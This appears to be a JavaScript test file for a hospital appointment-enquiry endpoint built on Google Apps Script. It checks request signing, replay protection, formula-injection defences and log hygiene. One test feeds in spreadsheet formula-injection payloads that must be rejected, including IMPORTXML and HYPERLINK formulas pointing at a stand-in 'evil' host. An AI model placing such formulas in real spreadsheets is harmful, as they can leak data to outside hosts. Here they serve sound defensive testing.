// Direct tests of apps-script/Code.gs (real file, simulated Google services):
// authentication, replay protection, formula injection, header verification,
// the read-only setup check and log hygiene.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import { istDate } from '../src/scripts/shared/appointment-validation.js';
import { createAppsScriptSim, SPREADSHEET_ID, HEADERS } from './helpers/apps-script-sim.js';

const SECRET = crypto.randomBytes(32).toString('base64url');
const PROPS = { API_MODE: 'PRODUCTION', API_SECRET: SECRET, SPREADSHEET_ID };
const PROTOCOL = 'kimaya-appt-v1';
const hmac = (m) => crypto.createHmac('sha256', SECRET).update(m, 'utf8').digest('hex');
const sha = (m) => crypto.createHash('sha256').update(m, 'utf8').digest('hex');
const B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
const newId = () => 'KIM-' + Array.from(crypto.randomBytes(16), (b) => B32[b & 31]).join('');

function envelope(enquiryOver = {}, over = {}) {
  const enquiry_json = JSON.stringify({ doctor_name: 'Dr. Samhitha Alukur', name: 'Sim Patient', phone: '+919876512345', date: istDate(Date.now(), 3), source_page: '/doctors/', ...enquiryOver });
  const e = { v: 1, ts: Date.now(), nonce: crypto.randomBytes(16).toString('hex'), mode: 'PRODUCTION', submission_id: newId(), client: crypto.randomBytes(16).toString('hex'), enquiry_json, ...over };
  e.sig = over.sig ?? hmac([PROTOCOL, 'req', e.ts, e.nonce, e.mode, e.submission_id, e.client, sha(e.enquiry_json)].join('|'));
  return e;
}
const verifyResponse = (r) => r.sig === hmac([PROTOCOL, 'resp', r.nonce, r.ok, r.code, r.submission_id, r.duplicate, r.replayed, r.mode, r.ts].join('|'));

test('a correctly signed request writes one row and returns a signed "created" response', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  const e = envelope();
  const r = sim.doPost(JSON.stringify(e));
  assert.equal(r.ok, true);
  assert.equal(r.code, 'created');
  assert.equal(r.submission_id, e.submission_id);
  assert.equal(r.nonce, e.nonce);
  assert.ok(verifyResponse(r), 'response signature verifies with the shared secret');
  assert.equal(sim.dataRows().length, 1);
});

test('replay protection: the same nonce is accepted only once', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  const body = JSON.stringify(envelope());
  assert.equal(sim.doPost(body).code, 'created');
  const again = sim.doPost(body);
  assert.equal(again.ok, false);
  assert.equal(again.code, 'replay');
  assert.ok(verifyResponse(again));
  assert.equal(sim.dataRows().length, 1);
});

test('unsigned, tampered, stale, future-dated and malformed requests are rejected before any sheet access', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  const good = envelope();
  const tampered = { ...good, enquiry_json: good.enquiry_json.replace('Sim Patient', 'Evil Patient') };
  const stale = envelope({}, { ts: Date.now() - 6 * 60 * 1000 });
  const future = envelope({}, { ts: Date.now() + 6 * 60 * 1000 });
  const wrongKey = envelope({}, { sig: crypto.createHmac('sha256', 'x'.repeat(40)).update('anything').digest('hex') });
  const bodies = [
    '', 'not json', '[]', '{}', JSON.stringify({ ...good, sig: undefined }), JSON.stringify(tampered), JSON.stringify(stale),
    JSON.stringify(future), JSON.stringify(wrongKey), JSON.stringify({ ...good, submission_id: 'SAM-ABCDEFGHIJKLMNOP' }),
    JSON.stringify({ ...good, nonce: 'short' }), JSON.stringify({ ...good, v: 2 }), 'x'.repeat(9000)
  ];
  for (const b of bodies) {
    const r = sim.doPost(b);
    assert.deepEqual(r, { v: 1, ok: false, code: 'unauthorized' }, b.slice(0, 60));
  }
  assert.equal(sim.stats.openById, 0, 'spreadsheet never opened for unauthenticated requests');
  assert.equal(sim.dataRows().length, 0);
});

test('signed but invalid content is refused (defence in depth) — including formula-like values', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  const bad = [
    { doctor_name: 'Dr. Other' },
    { name: '=IMPORTXML("http://evil","//a")' },
    { name: '+cmd' },
    { name: '@SUM(A1)' },
    { name: '-2+3' },
    { name: 'Name 1' },
    { phone: '=1+1' },
    { phone: '9876512345' },
    { phone: '+910987654321' },
    { date: '2020-01-01' },
    { date: istDate(Date.now(), 400) },
    { date: '=TODAY()' },
    { source_page: '=HYPERLINK("http://evil")' },
    { source_page: 'https://evil.example/' },
    { extra: 'field' }
  ];
  for (const over of bad) {
    const r = sim.doPost(JSON.stringify(envelope(over)));
    assert.equal(r.code, 'invalid', JSON.stringify(over));
    assert.ok(verifyResponse(r));
  }
  assert.equal(sim.dataRows().length, 0);
});

test('formula injection: every written cell is text (leading apostrophe), so nothing can execute', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  sim.doPost(JSON.stringify(envelope({ name: "O'Brien-Smith", phone: '+12125550100' })));
  const row = sim.dataRows()[0];
  for (const c of row.slice(0, 8)) assert.ok(c.startsWith("'"), c);
  assert.equal(row[8], '');
});

test('mode must be PRODUCTION on both sides; anything else writes nothing', () => {
  for (const mode of ['TEST', '', undefined, 'production ']) {
    const sim = createAppsScriptSim({ properties: { ...PROPS, API_MODE: mode } });
    const r = sim.doPost(JSON.stringify(envelope()));
    if (mode === 'production ') {
      assert.equal(r.code, 'created'); // trimmed + case-insensitive "PRODUCTION"
      continue;
    }
    assert.deepEqual(r, { v: 1, ok: false, code: 'server_config' });
    assert.equal(sim.dataRows().length, 0);
  }
  const sim = createAppsScriptSim({ properties: PROPS });
  const r = sim.doPost(JSON.stringify(envelope({}, { mode: 'TEST' })));
  assert.equal(r.code, 'mode_mismatch');
  assert.equal(sim.dataRows().length, 0);
});

test('verifyAppointmentApiSetup is read-only and reveals no secret', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  sim.doPost(JSON.stringify(envelope()));
  const before = JSON.stringify(sim.sheet().rows);
  const cacheBefore = sim.cache.size;
  const appendsBefore = sim.sheet().appendCalls;
  const result = sim.verifyAppointmentApiSetup();
  assert.equal(result.ok, true);
  assert.equal(result.mode, 'PRODUCTION');
  assert.equal(result.sheet, 'Enquiries');
  assert.equal(result.spreadsheet, 'Kimaya Hospital - Appointment Enquiries');
  assert.equal(result.headers, 9);
  assert.equal(result.data_rows, 1);
  assert.match(result.key_id, /^[0-9a-f]{8}$/);
  assert.equal(JSON.stringify(sim.sheet().rows), before, 'no cell changed');
  assert.equal(sim.sheet().appendCalls, appendsBefore, 'nothing appended');
  assert.equal(sim.cache.size, cacheBefore, 'cache untouched');
  for (const l of sim.logs) assert.ok(!l.includes(SECRET) && !l.includes(SPREADSHEET_ID), l);
  assert.ok(!JSON.stringify(result).includes(SECRET));
  // And it refuses a misconfigured sheet loudly instead of "passing".
  const wrong = createAppsScriptSim({ properties: PROPS, headers: [...HEADERS.slice(0, 3), 'Full Name', 'Doctor Name', ...HEADERS.slice(5)] });
  assert.throws(() => wrong.verifyAppointmentApiSetup());
});

test('doGet reveals nothing; logs never contain patient data', () => {
  const sim = createAppsScriptSim({ properties: PROPS });
  assert.deepEqual(sim.doGet(), { ok: false, code: 'method_not_allowed' });
  sim.doPost(JSON.stringify(envelope({ name: 'Unique Lognamecheck', phone: '+919811122233' })));
  sim.doPost('garbage');
  for (const l of sim.logs) {
    assert.ok(!/Lognamecheck|9811122233|Samhitha|doctors/.test(l), l);
    assert.doesNotThrow(() => JSON.parse(l));
  }
});
